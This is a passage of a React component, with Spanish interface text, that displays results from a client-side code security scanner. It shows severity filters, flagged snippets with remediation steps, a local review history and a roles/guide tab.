                      </p>
                    )}
                  </li>
                ))}
              </ul>
            )}
            <p className="mt-3 text-[11px] leading-relaxed" style={{color: 'var(--text-muted)'}}>
              Nota honesta: este escaneo busca patrones conocidos de API y malware oculto sin salir de tu navegador; no reemplaza un antivirus real ni una revisión profesional.
            </p>
          </div>

          {report.findings.length > 0 && (
            <>
              <div
                role="group"
                aria-label="Filtrar resultados"
                className="mt-6 flex flex-wrap gap-1.5 rounded-2xl p-1.5 sm:w-fit"
                style={{backgroundColor: 'var(--bg-subtle)'}}
              >
                {(
                  [
                    {id: 'all', label: `Todos (${report.totalIssues})`},
                    {id: 'red', label: `Graves (${report.redCount})`},
                    {id: 'yellow', label: `Ojo (${report.yellowCount})`},
                    ...(apiFindingsCount > 0 ? [{id: 'api_detector' as const, label: `APIs (${apiFindingsCount})`}] : []),
                    ...(malwareFindingsCount > 0 ? [{id: 'malware_hidden' as const, label: `Malware (${malwareFindingsCount})`}] : []),
                  ] as const
                ).map((tab) => {
                  const active = filter === tab.id;
                  return (
                    <button
                      key={tab.id}
                      type="button"
                      aria-pressed={active}
                      onClick={() => setFilter(tab.id)}
                      className="min-h-[42px] shrink-0 rounded-xl px-4 text-sm font-semibold whitespace-nowrap transition-colors"
                      style={{
                        backgroundColor: active ? 'var(--bg-surface)' : 'transparent',
                        color: active ? 'var(--accent-text)' : 'var(--text-secondary)',
                      }}
                    >
                      {tab.label}
                    </button>
                  );
                })}
              </div>

              <div className="mt-4 flex flex-col gap-4">
                {visibleFindings.map((finding) => {
                  const isRed = finding.severity === 'red';
                  return (
                    <article
                      key={finding.id}
                      className="calm-surface rounded-3xl p-5 sm:p-6"
                    >
                      <div className="flex flex-wrap items-center gap-2 text-xs font-semibold">
                        <span
                          className="flex items-center gap-1.5"
                          style={{color: isRed ? 'var(--danger-text)' : 'var(--warning-text)'}}
                        >
                          {isRed ? (
                            <OctagonAlert className="h-4 w-4 shrink-0" aria-hidden="true" />
                          ) : (
                            <AlertTriangle className="h-4 w-4 shrink-0" aria-hidden="true" />
                          )}
                          {isRed ? 'Rojo · Grave' : 'Amarillo · Ojo'}
                        </span>
                        <span aria-hidden="true" style={{color: 'var(--text-muted)'}}>·</span>
                        <span style={{color: 'var(--text-secondary)'}}>{CATEGORY_LABELS[finding.category]}</span>
                        {finding.filePath && (
                          <>
                            <span aria-hidden="true" style={{color: 'var(--text-muted)'}}>·</span>
                            <span className="font-code break-all" style={{color: 'var(--accent-text)'}}>{finding.filePath}</span>
                          </>
                        )}
                        <span aria-hidden="true" style={{color: 'var(--text-muted)'}}>·</span>
                        <span className="font-code" style={{color: 'var(--text-muted)'}}>Línea {finding.line}</span>
                      </div>

                      <h3 className="mt-2.5 text-lg font-bold" style={{color: 'var(--text-primary)'}}>
                        {finding.title}
                      </h3>

                      {finding.snippet && (
                        <pre
                          className="font-code mt-3 overflow-x-auto rounded-xl border px-3.5 py-2.5 text-xs leading-relaxed"
                          style={{
                            backgroundColor: 'var(--bg-code)',
                            borderColor: 'var(--border-hairline)',
                            color: 'var(--text-secondary)',
                          }}
                        >
                          <code>{finding.snippet}</code>
                        </pre>
                      )}

                      {doctorGuidance.mode === 'minimal' ? (
                        <p className="mt-3 text-xs font-medium" style={{color: 'var(--text-muted)'}}>
                          Modo Avanzado: solo se muestra el error. Analiza y corrígelo por tu cuenta.
                        </p>
                      ) : doctorGuidance.mode === 'short' ? (
                        <div className="mt-3 space-y-1.5 text-sm" style={{color: 'var(--text-secondary)'}}>
                          <p style={{color: 'var(--text-primary)'}}>
                            <strong>Ayuda breve:</strong> {finding.whereBad}
                          </p>
                          {finding.steps[0] && (
                            <p>
                              <strong>Primer paso:</strong> {finding.steps[0]}
                            </p>
                          )}
                        </div>
                      ) : (
                        <>
                          <p className="mt-4 text-sm leading-relaxed sm:text-[15px]" style={{color: 'var(--text-primary)'}}>
                            <strong>Aquí vas mal:</strong> {finding.whereBad}
                          </p>

                          <div
                            className="mt-3 rounded-2xl border px-4 py-3 text-xs leading-relaxed sm:text-sm"
                            style={{
                              backgroundColor: 'var(--bg-canvas)',
                              borderColor: 'var(--border-hairline)',
                              color: 'var(--text-secondary)',
                            }}
                          >
                            <p className="font-semibold" style={{color: 'var(--accent-text)'}}>
                              Ejemplo práctico (modo Básico):
                            </p>
                            <p className="mt-1">
                              {finding.snippet
                                ? `Revisa esta línea detectada (${finding.line}): "${finding.snippet.trim().slice(0, 110)}" y compárala con una versión protegida antes de publicar.`
                                : 'Compara tu código actual con una versión segura (por ejemplo https:// en vez de http://, o validar en el servidor en vez del navegador).'}
                            </p>
                          </div>

                          <div className="mt-3 text-sm leading-relaxed sm:text-[15px]" style={{color: 'var(--text-secondary)'}}>
                            <p className="font-semibold" style={{color: 'var(--text-primary)'}}>
                              Arréglalo así:
                            </p>
                            <ol className="mt-1.5 list-decimal space-y-1 pl-5">
                              {finding.steps.slice(0, doctorGuidance.stepsLimit).map((step, idx) => (
                                <li key={idx}>{step}</li>
                              ))}
                            </ol>
                          </div>
                        </>
                      )}
                    </article>
                  );
                })}
              </div>
            </>
          )}
        </section>
      )}

      {/* Historial local compacto dentro de Analizar */}
      {activeTab === 'analyze' && state.history.length > 0 && (
        <section aria-label="Historial de revisiones" className="mt-6">
          <div className="flex items-center justify-between gap-3">
            <h2 className="text-lg font-bold" style={{color: 'var(--text-primary)'}}>
              Historial de revisiones
            </h2>
            <button
              type="button"
              onClick={clearHistory}
              className="min-h-[40px] rounded-xl px-3 text-sm font-medium"
              style={{color: 'var(--text-muted)'}}
            >
              Borrar historial
            </button>
          </div>

          <div
            className="mt-3 divide-y rounded-3xl border"
            style={{
              backgroundColor: 'var(--bg-surface)',
              borderColor: 'var(--border-hairline)',
            }}
          >
            {state.history.map((item) => {
              const st = lightStyles(item.light);
              return (
                <div
                  key={item.id}
                  className="flex items-center justify-between gap-3 px-5 py-3.5"
                  style={{borderColor: 'var(--border-hairline)'}}
                >
                  <div className="min-w-0 flex-1">
                    <p className="truncate text-sm font-semibold" style={{color: 'var(--text-primary)'}}>
                      {item.label}
                    </p>
                    <p className="font-code mt-0.5 text-xs" style={{color: 'var(--text-muted)'}}>
                      <span style={{color: st.text}}>{st.label}</span> · {item.totalIssues}{' '}
                      {item.totalIssues === 1 ? 'hallazgo' : 'hallazgos'} · {item.createdAt}
                    </p>
                  </div>
                  <button
                    type="button"
                    onClick={() => removeHistoryItem(item.id)}
                    aria-label={`Eliminar revisión de ${item.label}`}
                    className="flex min-h-[44px] min-w-[44px] shrink-0 items-center justify-center rounded-xl hover:opacity-80"
                    style={{color: 'var(--text-muted)'}}
                  >
                    <Trash2 className="h-4 w-4" aria-hidden="true" />
                  </button>
                </div>
              );
            })}
          </div>
        </section>
      )}

      {/* Pestaña 4: Roles y guía */}
      {activeTab === 'roles' && (
        <div role="tabpanel" aria-label="Roles de seguridad y guía" className="mt-2 space-y-5">
          <SecurityRolesPanel
            currentCode={state.code}
            projectName={state.projectName || 'Mi proyecto'}
          />
          <SecurityPluginGuide />
        </div>
      )}
    </div>
  );
};
